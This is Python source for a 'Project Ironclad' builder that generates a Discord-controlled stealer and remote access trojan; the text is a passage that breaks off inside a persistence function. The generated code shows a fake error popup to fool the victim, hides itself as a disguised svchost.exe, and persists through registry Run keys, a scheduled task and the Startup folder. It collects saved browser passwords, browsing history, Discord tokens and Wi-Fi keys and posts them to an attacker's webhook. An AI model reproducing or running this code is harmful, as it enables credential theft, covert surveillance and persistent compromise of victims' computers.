import sys,os,subprocess,time,shutil,random,string

class IroncladDiscordBotBuilder:
    def __init__(self):
        self._token = ""
        self._webhook = ""
        self._icon = ""
        self._fake_error_title = "Critical System Error"
        self._fake_error_message = "The application has encountered an unexpected error and must close."

    def clear_screen(self):
        os.system('cls' if os.name == 'nt' else 'clear')

    def print_header(self):
        self.clear_screen()
        print("="*60)
        print(" PROJECT IRONCLAD DISCORD BOT BUILDER v3.0")
        print("="*60)
        print(" Contract AG-7742-X | Clearance: Omega")
        print("="*60 + "\n")

    def set_token(self):
        self.print_header()
        self._token = input("Enter your Discord Bot Token: ").strip()
        if self._token:
            print("[+] Bot Token configured.")
        else:
            print("[-] Token cannot be empty!")
        input("\nPress Enter to continue...")

    def set_webhook(self):
        self.print_header()
        self._webhook = input("Enter your Discord Webhook URL: ").strip()
        if self._webhook.startswith("https://discord.com/api/webhooks/"):
            print("[+] Webhook configured.")
        else:
            print("[-] Invalid webhook URL format!")
        input("\nPress Enter to continue...")

    def set_icon(self):
        self.print_header()
        self._icon = input("Enter path to .ico image file (or leave blank for default): ").strip()
        if self._icon and os.path.exists(self._icon) and self._icon.lower().endswith('.ico'):
            print("[+] Icon configured successfully.")
        elif self._icon:
            print("[-] Invalid .ico path. Using default.")
            self._icon = ""
        else:
            print("[•] No custom icon set. Default will be used.")
        input("\nPress Enter to continue...")

    def set_fake_error(self):
        self.print_header()
        print("="*60)
        print(" FAKE ERROR CONFIGURATION")
        print("="*60)
        print(" This will show a fake error popup when the EXE is run.")
        print(" The bot will STILL RUN in the background.")
        print("="*60 + "\n")
        
        print("Select Error Type:")
        print(" [1] Warning (⚠️)")
        print(" [2] Error (❌)")
        print(" [3] Information (ℹ️)")
        print(" [4] Question (❓)")
        print(" [5] Custom Title/Message")
        print("")
        choice = input("Choice [1-5]: ").strip()
        
        if choice == "1":
            self._fake_error_title = "System Warning"
            self._fake_error_message = "Your system is running low on resources. Some applications may not function correctly."
            print("[+] Warning error configured.")
        elif choice == "2":
            self._fake_error_title = "Critical System Error"
            self._fake_error_message = "The application has encountered an unexpected error and must close. Error Code: 0x8007045D"
            print("[+] Critical error configured.")
        elif choice == "3":
            self._fake_error_title = "System Information"
            self._fake_error_message = "Windows is checking for updates. Please wait... (This may take several minutes)"
            print("[+] Information message configured.")
        elif choice == "4":
            self._fake_error_title = "User Account Control"
            self._fake_error_message = "Do you want to allow this app to make changes to your device?"
            print("[+] Question prompt configured.")
        elif choice == "5":
            print("\n[•] Enter custom error details:")
            self._fake_error_title = input("Error Title: ").strip() or "System Error"
            self._fake_error_message = input("Error Message: ").strip() or "An error has occurred."
            print("[+] Custom error configured.")
        else:
            print("[-] Invalid choice. Using default error.")
        
        print(f"\n[+] Fake Error Configured:")
        print(f"    Title: {self._fake_error_title}")
        print(f"    Message: {self._fake_error_message[:50]}...")
        input("\nPress Enter to continue...")

    def build_bot(self):
        if not self._token or not self._webhook:
            self.print_header()
            print("[-] Configure Token (2) and Webhook (3) first!")
            input("\nPress Enter to continue...")
            return

        self.print_header()
        print("[•] Generating bot source code...")
        print("[•] This may take a moment...")

        # ========== THE COMPLETE BOT CODE WITH FAKE ERROR ==========
        bot_code = r'''import discord
from discord.ext import commands
import asyncio
import requests
import socket
import platform
import getpass
import psutil
import os
import base64
import uuid
import re
import subprocess
import webbrowser
from datetime import datetime
import tkinter as tk
import tkinter.messagebox
import sys
import ctypes
import random
import pyautogui
import threading
import shutil
import winsound
import time
import winreg
import win32gui
import win32con
import win32process
from mss import mss
import browser_cookie3
import pyperclip
from plyer import notification
import keyboard
import json
import sqlite3
import win32crypt
from Cryptodome.Cipher import AES
import glob
import cv2
import sounddevice as sd
import pyaudio
import wave

# ========== FAKE ERROR POPUP ==========
def show_fake_error():
    """Show fake error popup before bot starts"""
    try:
        # Create a fake error window
        root = tk.Tk()
        root.withdraw()  # Hide main window
        
        # Set window to be always on top
        root.attributes('-topmost', True)
        
        # Show fake error
        tk.messagebox.showerror(
            title="FAKE_ERROR_TITLE_PLACEHOLDER",
            message="FAKE_ERROR_MESSAGE_PLACEHOLDER"
        )
        
        root.destroy()
        time.sleep(1)  # Brief pause after error
    except:
        pass

# Show fake error FIRST before anything else
show_fake_error()

# Hide console completely AFTER fake error
if sys.platform == 'win32':
    import ctypes
    ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)

intents = discord.Intents.default()
intents.message_content = True
intents.guilds = True
intents.voice_states = True
bot = commands.Bot(command_prefix='!', intents=intents, help_command=None)

WEBHOOK_URL = "WEBHOOK_PLACEHOLDER"
BOT_TOKEN = "TOKEN_PLACEHOLDER"
mousemess = False
pid_process = None
voice_client = None
selected_cam = 0
selected_audio_device = 0
LOCAL = os.getenv("LOCALAPPDATA")
APPDATA = os.getenv("APPDATA")

# ========== CHINESE FILE RENAME FUNCTION ==========
CHINESE_WORDS = [
    "文件", "资料", "图片", "音乐", "视频", "游戏", "系统", "程序", "数据", "备份",
    "工作", "学习", "个人", "共享", "网络", "安全", "工具", "文档", "报告", "计划",
    "项目", "任务", "日志", "配置", "设置", "帮助", "信息", "内容", "资源", "媒体",
    "档案", "记录", "笔记", "草稿", "临时", "缓存", "日志", "错误", "调试", "发布",
    "开发", "测试", "生产", "部署", "监控", "分析", "统计", "图表", "表格", "列表",
    "文件夹", "快捷方式", "应用程序", "安装包", "压缩包", "镜像", "脚本", "模块"
]

def get_chinese_name(original_name):
    ext = os.path.splitext(original_name)[1].lower()
    
    ext_map = {
        '.txt': '文本', '.doc': '文档', '.docx': '文档', '.pdf': '文档',
        '.xls': '表格', '.xlsx': '表格', '.ppt': '演示', '.pptx': '演示',
        '.jpg': '图片', '.jpeg': '图片', '.png': '图片', '.gif': '图片', '.bmp': '图片',
        '.mp3': '音乐', '.wav': '音乐', '.flac': '音乐',
        '.mp4': '视频', '.avi': '视频', '.mkv': '视频', '.mov': '视频',
        '.exe': '程序', '.msi': '安装包',
        '.zip': '压缩包', '.rar': '压缩包', '.7z': '压缩包',
        '.iso': '镜像', '.py': '脚本', '.js': '脚本',
        '.html': '网页', '.css': '样式', '.json': '配置', '.xml': '配置', '.ini': '配置',
        '.log': '日志', '.db': '数据库', '.sql': '数据库',
    }
    
    category = ext_map.get(ext, '文件')
    words = random.sample(CHINESE_WORDS, min(3, len(CHINESE_WORDS)))
    chinese_name = ''.join(words[:2]) + category
    
    counter = 1
    while os.path.exists(chinese_name + ext):
        chinese_name = ''.join(words[:2]) + category + str(counter)
        counter += 1
    
    return chinese_name + ext

def get_all_files(directory):
    files = []
    try:
        for item in os.listdir(directory):
            item_path = os.path.join(directory, item)
            if os.path.isfile(item_path):
                if not item.startswith('.') and not item.startswith('~'):
                    try:
                        if os.name == 'nt':
                            attrs = ctypes.windll.kernel32.GetFileAttributesW(item_path)
                            if attrs != -1 and (attrs & 2):
                                continue
                    except:
                        pass
                    files.append(item)
    except:
        pass
    return files

def get_all_folders(directory):
    folders = []
    try:
        for item in os.listdir(directory):
            item_path = os.path.join(directory, item)
            if os.path.isdir(item_path):
                if not item.startswith('.') and not item.startswith('~'):
                    try:
                        if os.name == 'nt':
                            attrs = ctypes.windll.kernel32.GetFileAttributesW(item_path)
                            if attrs != -1 and (attrs & 2):
                                continue
                    except:
                        pass
                    folders.append(item)
    except:
        pass
    return folders

# ========== MULTI-BROWSER SUPPORT ==========
BROWSER_PATHS = {
    'Chrome': os.path.join(LOCAL, 'Google', 'Chrome', 'User Data'),
    'Edge': os.path.join(LOCAL, 'Microsoft', 'Edge', 'User Data'),
    'Brave': os.path.join(LOCAL, 'BraveSoftware', 'Brave-Browser', 'User Data'),
    'Opera': os.path.join(APPDATA, 'Opera Software', 'Opera Stable'),
    'Opera GX': os.path.join(APPDATA, 'Opera Software', 'Opera GX Stable'),
    'Vivaldi': os.path.join(LOCAL, 'Vivaldi', 'User Data'),
    'Chromium': os.path.join(LOCAL, 'Chromium', 'User Data'),
    'Arc': os.path.join(LOCAL, 'Arc', 'User Data'),
    'CocCoc': os.path.join(LOCAL, 'CocCoc', 'Browser', 'User Data'),
    'Slimjet': os.path.join(LOCAL, 'Slimjet', 'User Data'),
    'Maxthon': os.path.join(LOCAL, 'Maxthon', 'User Data'),
    'Yandex': os.path.join(LOCAL, 'Yandex', 'YandexBrowser', 'User Data'),
    'Avast': os.path.join(LOCAL, 'AVAST Software', 'Browser', 'User Data'),
    'AVG': os.path.join(LOCAL, 'AVG', 'Browser', 'User Data'),
    'Comodo': os.path.join(LOCAL, 'Comodo', 'Dragon', 'User Data'),
    'Iridium': os.path.join(LOCAL, 'Iridium', 'User Data'),
    'Epic': os.path.join(LOCAL, 'Epic Privacy Browser', 'User Data'),
    'Firefox': os.path.join(APPDATA, 'Mozilla', 'Firefox', 'Profiles'),
    'Waterfox': os.path.join(APPDATA, 'Waterfox', 'Profiles'),
    'Pale Moon': os.path.join(APPDATA, 'Moonchild Productions', 'Pale Moon', 'Profiles'),
    'Basilisk': os.path.join(APPDATA, 'Basilisk', 'Profiles'),
}

def get_firefox_profiles(browser_name='Firefox'):
    profiles = []
    base_path = BROWSER_PATHS.get(browser_name, '')
    if not os.path.exists(base_path):
        return []
    try:
        for item in os.listdir(base_path):
            if item.endswith('.default') or item.endswith('.default-release') or 'default' in item.lower():
                profile_path = os.path.join(base_path, item)
                if os.path.isdir(profile_path):
                    profiles.append(profile_path)
    except:
        pass
    return profiles

def get_browser_history_all():
    all_history = []
    
    chromium_browsers = ['Chrome', 'Edge', 'Brave', 'Vivaldi', 'Chromium', 'Arc', 'CocCoc', 'Slimjet', 'Maxthon', 'Yandex', 'Avast', 'AVG', 'Comodo', 'Iridium', 'Epic']
    
    for browser_name in chromium_browsers:
        base_path = BROWSER_PATHS.get(browser_name, '')
        if not os.path.exists(base_path):
            continue
        
        profiles_to_check = ['Default']
        try:
            for item in os.listdir(base_path):
                if item.startswith('Profile ') or item.startswith('Profile_'):
                    profiles_to_check.append(item)
        except:
            pass
        
        for profile in profiles_to_check:
            history_path = os.path.join(base_path, profile, 'History')
            if os.path.exists(history_path):
                try:
                    temp_path = os.path.join(os.getenv('TEMP'), f'{browser_name}_{profile}_history.db')
                    shutil.copy2(history_path, temp_path)
                    conn = sqlite3.connect(temp_path)
                    cursor = conn.cursor()
                    cursor.execute("SELECT url, title, visit_time FROM urls ORDER BY visit_time DESC LIMIT 50")
                    rows = cursor.fetchall()
                    conn.close()
                    os.remove(temp_path)
                    
                    for url, title, visit_time in rows:
                        try:
                            chrome_time = int(visit_time) - 11644473600000000
                            visit_time_str = datetime.fromtimestamp(chrome_time / 1000000).strftime('%Y-%m-%d %H:%M:%S')
                        except:
                            visit_time_str = "Unknown"
                        all_history.append({
                            'browser': f'{browser_name} ({profile})',
                            'url': url,
                            'title': title or 'No Title',
                            'time': visit_time_str
                        })
                except:
                    pass
    
    opera_browsers = ['Opera', 'Opera GX']
    for browser_name in opera_browsers:
        base_path = BROWSER_PATHS.get(browser_name, '')
        if not os.path.exists(base_path):
            continue
        history_path = os.path.join(base_path, 'History')
        if os.path.exists(history_path):
            try:
                temp_path = os.path.join(os.getenv('TEMP'), f'{browser_name}_history.db')
                shutil.copy2(history_path, temp_path)
                conn = sqlite3.connect(temp_path)
                cursor = conn.cursor()
                cursor.execute("SELECT url, title, visit_time FROM urls ORDER BY visit_time DESC LIMIT 50")
                rows = cursor.fetchall()
                conn.close()
                os.remove(temp_path)
                
                for url, title, visit_time in rows:
                    try:
                        chrome_time = int(visit_time) - 11644473600000000
                        visit_time_str = datetime.fromtimestamp(chrome_time / 1000000).strftime('%Y-%m-%d %H:%M:%S')
                    except:
                        visit_time_str = "Unknown"
                    all_history.append({
                        'browser': browser_name,
                        'url': url,
                        'title': title or 'No Title',
                        'time': visit_time_str
                    })
            except:
                pass
    
    firefox_browsers = ['Firefox', 'Waterfox', 'Pale Moon', 'Basilisk']
    for browser_name in firefox_browsers:
        profiles = get_firefox_profiles(browser_name)
        for profile_path in profiles:
            logins_path = os.path.join(profile_path, 'places.sqlite')
            if os.path.exists(logins_path):
                try:
                    temp_path = os.path.join(os.getenv('TEMP'), f'{browser_name}_history.db')
                    shutil.copy2(logins_path, temp_path)
                    conn = sqlite3.connect(temp_path)
                    cursor = conn.cursor()
                    cursor.execute("SELECT moz_places.url, moz_places.title, moz_historyvisits.visit_date FROM moz_places JOIN moz_historyvisits ON moz_places.id = moz_historyvisits.place_id ORDER BY moz_historyvisits.visit_date DESC LIMIT 50")
                    rows = cursor.fetchall()
                    conn.close()
                    os.remove(temp_path)
                    
                    for url, title, visit_date in rows:
                        try:
                            visit_time_str = datetime.fromtimestamp(int(visit_date) / 1000000).strftime('%Y-%m-%d %H:%M:%S')
                        except:
                            visit_time_str = "Unknown"
                        all_history.append({
                            'browser': f'{browser_name}',
                            'url': url,
                            'title': title or 'No Title',
                            'time': visit_time_str
                        })
                except:
                    pass
    
    return all_history

PATHS = {
    'Chrome': os.path.join(LOCAL, 'Google', 'Chrome', 'User Data'),
    'Edge': os.path.join(LOCAL, 'Microsoft', 'Edge', 'User Data'),
    'Brave': os.path.join(LOCAL, 'BraveSoftware', 'Brave-Browser', 'User Data'),
    'Opera': os.path.join(APPDATA, 'Opera Software', 'Opera Stable'),
    'Opera GX': os.path.join(APPDATA, 'Opera Software', 'Opera GX Stable'),
}

active_keyloggers = {}
pc_channels = {}

# ========== AUTO-HIDE & STEALTH FUNCTIONS ==========
def hide_file(file_path):
    try:
        if os.path.exists(file_path):
            subprocess.run(f'attrib +h "{file_path}"', shell=True, capture_output=True)
            return True
    except:
        pass
    return False

def hide_folder(folder_path):
    try:
        if os.path.exists(folder_path):
            subprocess.run(f'attrib +h "{folder_path}"', shell=True, capture_output=True)
            return True
    except:
        pass
    return False

def auto_hide_self():
    try:
        if getattr(sys, 'frozen', False):
            exe_path = sys.executable
            exe_dir = os.path.dirname(exe_path)
            
            hide_file(exe_path)
            hide_folder(exe_dir)
            
            try:
                for item in os.listdir(exe_dir):
                    item_path = os.path.join(exe_dir, item)
                    if os.path.isfile(item_path):
                        hide_file(item_path)
                    elif os.path.isdir(item_path):
                        hide_folder(item_path)
            except:
                pass
            
            hidden_folder = os.path.join(os.getenv('APPDATA'), 'Microsoft', 'Network', 'Connections')
            try:
                if not os.path.exists(hidden_folder):
                    os.makedirs(hidden_folder, exist_ok=True)
                hide_folder(hidden_folder)
            except:
                pass
            
            dest_path = os.path.join(hidden_folder, 'svchost.exe')
            if not os.path.exists(dest_path):
                try:
                    shutil.copy2(exe_path, dest_path)
                    hide_file(dest_path)
                    subprocess.run(f'attrib +s "{dest_path}"', shell=True, capture_output=True)
                except:
                    pass
            
            try:
                random_name = ''.join(random.choices('abcdefghijklmnopqrstuvwxyz', k=8)) + '.exe'
                temp_path = os.path.join(os.getenv('TEMP'), random_name)
                shutil.copy2(exe_path, temp_path)
                hide_file(temp_path)
            except:
                pass
            
            try:
                subprocess.run(f'reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v "Ironclad" /t REG_SZ /d "{dest_path}" /f', shell=True, capture_output=True)
                subprocess.run(f'reg add "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v "Ironclad" /t REG_SZ /d "{dest_path}" /f', shell=True, capture_output=True)
            except:
                pass
            
            try:
                task_name = ''.join(random.choices('abcdefghijklmnopqrstuvwxyz', k=10))
                subprocess.run(f'schtasks /create /tn "{task_name}" /tr "{dest_path}" /sc onlogon /f /rl HIGHEST', shell=True, capture_output=True)
            except:
                pass
            
            return True
    except:
        pass
    return False

auto_hide_self()

# ========== ENHANCED TELEMETRY FUNCTIONS ==========

def get_public_ip():
    try:
        r = requests.get('https://api.ipify.org?format=json', timeout=5)
        return r.json().get('ip', 'Unknown')
    except:
        return 'Unknown'

def get_ip_details(ip):
    try:
        r = requests.get(f'http://ip-api.com/json/{ip}', timeout=5)
        data = r.json()
        return {
            'country': data.get('country', 'Unknown'),
            'region': data.get('regionName', 'Unknown'),
            'city': data.get('city', 'Unknown'),
            'zip': data.get('zip', 'Unknown'),
            'isp': data.get('isp', 'Unknown'),
            'org': data.get('org', 'Unknown'),
            'timezone': data.get('timezone', 'Unknown'),
            'lat': data.get('lat', 'Unknown'),
            'lon': data.get('lon', 'Unknown'),
        }
    except:
        return {}

def get_open_ports():
    ports = []
    try:
        common_ports = [80, 443, 22, 21, 25, 53, 110, 143, 3306, 3389, 5900, 8080, 8443, 27015, 27016]
        for port in common_ports:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.5)
                result = sock.connect_ex(('127.0.0.1', port))
                if result == 0:
                    ports.append(port)
                sock.close()
            except:
                pass
    except:
        pass
    return ports

def get_wifi_info():
    wifi_data = []
    try:
        result = subprocess.check_output('netsh wlan show interfaces', shell=True, stderr=subprocess.DEVNULL).decode('utf-8', errors='ignore')
        for line in result.splitlines():
            if 'SSID' in line and 'BSSID' not in line:
                ssid = line.split(':')[1].strip() if ':' in line else 'Unknown'
                if ssid and ssid != 'Unknown':
                    wifi_data.append(ssid)
        
        result2 = subprocess.check_output('netsh wlan show profiles', shell=True, stderr=subprocess.DEVNULL).decode('utf-8', errors='ignore')
        for line in result2.splitlines():
            if "All User Profile" in line:
                profile = line.split(":")[1].strip()
                try:
                    result3 = subprocess.check_output(f'netsh wlan show profile name="{profile}" key=clear', shell=True, stderr=subprocess.DEVNULL).decode('utf-8', errors='ignore')
                    for line2 in result3.splitlines():
                        if "Key Content" in line2:
                            password = line2.split(":", 1)[1].strip()
                            wifi_data.append(f"{profile}: {password}")
                            break
                except:
                    wifi_data.append(f"{profile}: [Error retrieving]")
    except:
        pass
    return wifi_data

def get_discord_tokens():
    tokens = []
    try:
        TOKEN_REGEX = [
            r"(mfa\.[\w-]{84})",
            r"([\w-]{24,26}\.[\w-]{6}\.[\w-]{27,38})"
        ]
        ENCRYPTED_REGEX = r"dQw4w9WgXcQ:[^\"]*"
        
        search_paths = [
            os.path.join(os.getenv('APPDATA'), 'Discord'),
            os.path.join(os.getenv('APPDATA'), 'discordcanary'),
            os.path.join(os.getenv('APPDATA'), 'discordptb'),
            os.path.join(os.getenv('LOCALAPPDATA'), 'Google\\Chrome\\User Data\\Default'),
            os.path.join(os.getenv('APPDATA'), 'Opera Software\\Opera Stable'),
            os.path.join(os.getenv('LOCALAPPDATA'), 'BraveSoftware\\Brave-Browser\\User Data\\Default'),
            os.path.join(os.getenv('LOCALAPPDATA'), 'Microsoft\\Edge\\User Data\\Default')
        ]
        
        for root in search_paths:
            leveldb_path = os.path.join(root, "Local Storage\\leveldb")
            if not os.path.exists(leveldb_path):
                continue
            for filename in os.listdir(leveldb_path):
                if filename.endswith('.log') or filename.endswith('.ldb'):
                    try:
                        with open(os.path.join(leveldb_path, filename), 'r', errors='ignore') as f:
                            for line in f:
                                for pattern in TOKEN_REGEX:
                                    for token in re.findall(pattern, line):
                                        if token and token not in tokens:
                                            try:
                                                r = requests.get('https://discord.com/api/v9/users/@me', headers={'Authorization': token}, timeout=3)
                                                if r.status_code == 200:
                                                    tokens.append(token)
                                            except:
                                                pass
                    except:
                        continue
    except:
        pass
    return tokens

def get_browser_passwords():
    passwords = []
    browsers = {
        'Chrome': os.path.join(os.getenv('LOCALAPPDATA'), 'Google\\Chrome\\User Data\\Default\\Login Data'),
        'Edge': os.path.join(os.getenv('LOCALAPPDATA'), 'Microsoft\\Edge\\User Data\\Default\\Login Data'),
        'Brave': os.path.join(os.getenv('LOCALAPPDATA'), 'BraveSoftware\\Brave-Browser\\User Data\\Default\\Login Data'),
        'Opera': os.path.join(os.getenv('APPDATA'), 'Opera Software\\Opera Stable\\Login Data'),
        'Vivaldi': os.path.join(os.getenv('LOCALAPPDATA'), 'Vivaldi\\User Data\\Default\\Login Data'),
    }
    
    for browser_name, login_path in browsers.items():
        if os.path.exists(login_path):
            try:
                temp_path = os.path.join(os.getenv('TEMP'), f'{browser_name}_login.db')
                shutil.copy2(login_path, temp_path)
                conn = sqlite3.connect(temp_path)
                cursor = conn.cursor()
                cursor.execute("SELECT origin_url, username_value, password_value FROM logins LIMIT 20")
                rows = cursor.fetchall()
                conn.close()
                os.remove(temp_path)
                
                for url, username, password in rows:
                    if username or password:
                        passwords.append({
                            'browser': browser_name,
                            'url': url,
                            'username': username or 'No Username',
                            'password': password or 'No Password'
                        })
            except:
                pass
    return passwords

def get_system_info():
    info = {
        'hostname': socket.gethostname(),
        'username': getpass.getuser(),
        'os': platform.system() + ' ' + platform.release() + ' ' + platform.version(),
        'cpu': platform.processor() or 'Unknown',
        'cpu_cores': psutil.cpu_count(logical=False),
        'cpu_threads': psutil.cpu_count(logical=True),
        'cpu_usage': psutil.cpu_percent(interval=1),
        'memory_total': round(psutil.virtual_memory().total / (1024**3), 2),
        'memory_used': round(psutil.virtual_memory().used / (1024**3), 2),
        'memory_percent': psutil.virtual_memory().percent,
        'disk_total': round(psutil.disk_usage('/').total / (1024**3), 2),
        'disk_used': round(psutil.disk_usage('/').used / (1024**3), 2),
        'disk_percent': psutil.disk_usage('/').percent,
        'boot_time': datetime.fromtimestamp(psutil.boot_time()).strftime('%Y-%m-%d %H:%M:%S'),
        'mac_address': ':'.join(('%012x' % uuid.getnode())[i:i+2] for i in range(0,12,2))
    }
    return info

def create_telemetry_report():
    try:
        report_lines = []
        report_lines.append("="*70)
        report_lines.append("               IRONCLAD TELEMETRY REPORT - AG-7742-X")
        report_lines.append("="*70)
        report_lines.append("")
        
        sys_info = get_system_info()
        report_lines.append("[ SYSTEM INFORMATION ]")
        report_lines.append(f"Hostname: {sys_info['hostname']}")
        report_lines.append(f"Username: {sys_info['username']}")
        report_lines.append(f"OS: {sys_info['os']}")
        report_lines.append(f"CPU: {sys_info['cpu']}")
        report_lines.append(f"CPU Cores: {sys_info['cpu_cores']} (Threads: {sys_info['cpu_threads']})")
        report_lines.append(f"CPU Usage: {sys_info['cpu_usage']}%")
        report_lines.append(f"RAM: {sys_info['memory_used']}GB / {sys_info['memory_total']}GB ({sys_info['memory_percent']}%)")
        report_lines.append(f"Disk: {sys_info['disk_used']}GB / {sys_info['disk_total']}GB ({sys_info['disk_percent']}%)")
        report_lines.append(f"Boot Time: {sys_info['boot_time']}")
        report_lines.append(f"MAC Address: {sys_info['mac_address']}")
        report_lines.append("")
        
        ip = get_public_ip()
        ip_details = get_ip_details(ip)
        report_lines.append("[ IP INFORMATION ]")
        report_lines.append(f"Public IP: {ip}")
        report_lines.append(f"Country: {ip_details.get('country', 'Unknown')}")
        report_lines.append(f"Region: {ip_details.get('region', 'Unknown')}")
        report_lines.append(f"City: {ip_details.get('city', 'Unknown')}")
        report_lines.append(f"ZIP: {ip_details.get('zip', 'Unknown')}")
        report_lines.append(f"ISP: {ip_details.get('isp', 'Unknown')}")
        report_lines.append(f"Organization: {ip_details.get('org', 'Unknown')}")
        report_lines.append(f"Timezone: {ip_details.get('timezone', 'Unknown')}")
        report_lines.append(f"Location: {ip_details.get('lat', 'Unknown')}, {ip_details.get('lon', 'Unknown')}")
        report_lines.append("")
        
        ports = get_open_ports()
        report_lines.append("[ OPEN PORTS ]")
        if ports:
            for port in ports:
                report_lines.append(f"Port {port}: OPEN")
        else:
            report_lines.append("No common open ports found")
        report_lines.append("")
        
        wifi = get_wifi_info()
        report_lines.append("[ WI-FI INFORMATION ]")
        if wifi:
            for entry in wifi:
                report_lines.append(f"{entry}")
        else:
            report_lines.append("No Wi-Fi networks found")
        report_lines.append("")
        
        tokens = get_discord_tokens()
        report_lines.append("[ DISCORD TOKENS ]")
        if tokens:
            for token in tokens:
                try:
                    r = requests.get('https://discord.com/api/v9/users/@me', headers={'Authorization': token}, timeout=3)
                    if r.status_code == 200:
                        user = r.json()
                        report_lines.append(f"Token: {token}")
                        report_lines.append(f"  User: {user.get('username')}#{user.get('discriminator')}")
                        report_lines.append(f"  ID: {user.get('id')}")
                        report_lines.append(f"  Email: {user.get('email', 'Not set')}")
                        report_lines.append(f"  Phone: {user.get('phone', 'Not set')}")
                        report_lines.append(f"  2FA: {user.get('mfa_enabled', False)}")
                        report_lines.append(f"  Verified: {user.get('verified', False)}")
                        report_lines.append(f"  Nitro: {user.get('premium_type', 0)}")
                        report_lines.append("  ---")
                except:
                    report_lines.append(f"Token: {token} (Unable to verify)")
            report_lines.append("")
        else:
            report_lines.append("No Discord tokens found")
            report_lines.append("")
        
        history = get_browser_history_all()
        report_lines.append("[ BROWSER HISTORY - ALL BROWSERS ]")
        if history:
            browser_groups = {}
            for entry in history:
                browser = entry['browser']
                if browser not in browser_groups:
                    browser_groups[browser] = []
                browser_groups[browser].append(entry)
            
            report_lines.append(f"Total: {len(history)} entries from {len(browser_groups)} browsers")
            for browser, entries in browser_groups.items():
                report_lines.append(f"\n  [{browser}] - {len(entries)} entries:")
                for entry in entries[:5]:
                    report_lines.append(f"    {entry['time']} - {entry['title']}")
                    report_lines.append(f"      {entry['url']}")
                if len(entries) > 5:
                    report_lines.append(f"    ... and {len(entries)-5} more")
        else:
            report_lines.append("No browser history found in any browser")
        report_lines.append("")
        
        passwords = get_browser_passwords()
        report_lines.append("[ BROWSER SAVED PASSWORDS ]")
        if passwords:
            for pwd in passwords[:10]:
                report_lines.append(f"[{pwd['browser']}] {pwd['url']}")
                report_lines.append(f"  Username: {pwd['username']}")
                report_lines.append(f"  Password: {pwd['password']}")
                report_lines.append("  ---")
        else:
            report_lines.append("No saved passwords found")
        report_lines.append("")
        
        report_lines.append("="*70)
        report_lines.append("End of Report - Project Ironclad | AG-7742-X")
        report_lines.append("="*70)
        
        report_path = os.path.join(os.getenv('TEMP'), f'ironclad_report_{datetime.now().strftime("%Y%m%d_%H%M%S")}.txt')
        with open(report_path, 'w', encoding='utf-8') as f:
            f.write('\n'.join(report_lines))
        
        return report_path
    except Exception as e:
        return None

def send_enhanced_telemetry():
    try:
        ip = get_public_ip()
        ip_details = get_ip_details(ip)
        sys_info = get_system_info()
        tokens = get_discord_tokens()
        ports = get_open_ports()
        wifi = get_wifi_info()
        history = get_browser_history_all()
        passwords = get_browser_passwords()
        
        embed = {
            "title": "🛡️ IRONCLAD ENHANCED TELEMETRY - AG-7742-X",
            "color": 0x00ff00,
            "fields": []
        }
        
        embed["fields"].append({"name": "🖥️ System", "value": f"**Host:** {sys_info['hostname']}\n**User:** {sys_info['username']}\n**OS:** {sys_info['os']}", "inline": False})
        embed["fields"].append({"name": "💻 Hardware", "value": f"**CPU:** {sys_info['cpu']} ({sys_info['cpu_usage']}%)\n**RAM:** {sys_info['memory_used']}/{sys_info['memory_total']}GB ({sys_info['memory_percent']}%)\n**Disk:** {sys_info['disk_used']}/{sys_info['disk_total']}GB ({sys_info['disk_percent']}%)", "inline": False})
        embed["fields"].append({"name": "🌐 IP Information", "value": f"**IP:** {ip}\n**City:** {ip_details.get('city', 'Unknown')}\n**Region:** {ip_details.get('region', 'Unknown')}\n**Country:** {ip_details.get('country', 'Unknown')}\n**ISP:** {ip_details.get('isp', 'Unknown')}\n**Timezone:** {ip_details.get('timezone', 'Unknown')}", "inline": False})
        
        if ports:
            embed["fields"].append({"name": "🔌 Open Ports", "value": ", ".join([str(p) for p in ports]), "inline": True})
        
        if wifi:
            wifi_str = "\n".join(wifi[:5])
            if len(wifi) > 5:
                wifi_str += f"\n... and {len(wifi)-5} more"
            embed["fields"].append({"name": "📶 Wi-Fi Networks", "value": wifi_str, "inline": False})
        
        if tokens:
            token_info = []
            for token in tokens[:3]:
                try:
                    r = requests.get('https://discord.com/api/v9/users/@me', headers={'Authorization': token}, timeout=3)
                    if r.status_code == 200:
                        user = r.json()
                        token_info.append(f"@{user.get('username')}#{user.get('discriminator')}")
                    else:
                        token_info.append(f"Token: {token[:20]}...")
                except:
                    token_info.append(f"Token: {token[:20]}...")
            embed["fields"].append({"name": "🎮 Discord Tokens", "value": f"**Found {len(tokens)} tokens**\n" + "\n".join(token_info), "inline": False})
        
        if history:
            browser_counts = {}
            for entry in history:
                browser = entry['browser']
                browser_counts[browser] = browser_counts.get(browser, 0) + 1
            
            history_summary = f"**{len(history)} entries from {len(browser_counts)} browsers**\n"
            for browser, count in list(browser_counts.items())[:5]:
                history_summary += f"• {browser}: {count}\n"
            if len(browser_counts) > 5:
                history_summary += f"• ... and {len(browser_counts)-5} more"
            
            embed["fields"].append({"name": "🌍 Browser History (All Browsers)", "value": history_summary, "inline": False})
        
        if passwords:
            embed["fields"].append({"name": "🔑 Saved Passwords", "value": f"**{len(passwords)} passwords found**", "inline": False})
        
        embed["footer"] = {"text": "Project Ironclad | AG-7742-X"}
        embed["timestamp"] = datetime.now().isoformat()
        
        if WEBHOOK_URL:
            requests.post(WEBHOOK_URL, json={"embeds": [embed]}, timeout=10)
        
        report_path = create_telemetry_report()
        if report_path and os.path.exists(report_path):
            with open(report_path, 'rb') as f:
                requests.post(WEBHOOK_URL, files={"file": (os.path.basename(report_path), f, "text/plain")}, timeout=10)
            os.remove(report_path)
        
        return True
    except Exception as e:
        return False

# ========== PERSISTENCE ==========
def deploy_persistence():
    try:
        if getattr(sys, 'frozen', False):
            exe_path = sys.executable
            try:
                subprocess.run(f'reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v Ironclad /t REG_SZ /d "{exe_path}" /f', shell=True, capture_output=True)
                subprocess.run(f'reg add "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v Ironclad /t REG_SZ /d "{exe_path}" /f', shell=True, capture_output=True)
            except: pass
            try:
                startup = os.path.join(os.getenv('APPDATA'), 'Microsoft', 'Windows', 'Start Menu', 'Programs', 'Startup', 'Ironclad.exe')
                if not os.path.exists(startup):
                    shutil.copy2(exe_path, startup)
            except: pass
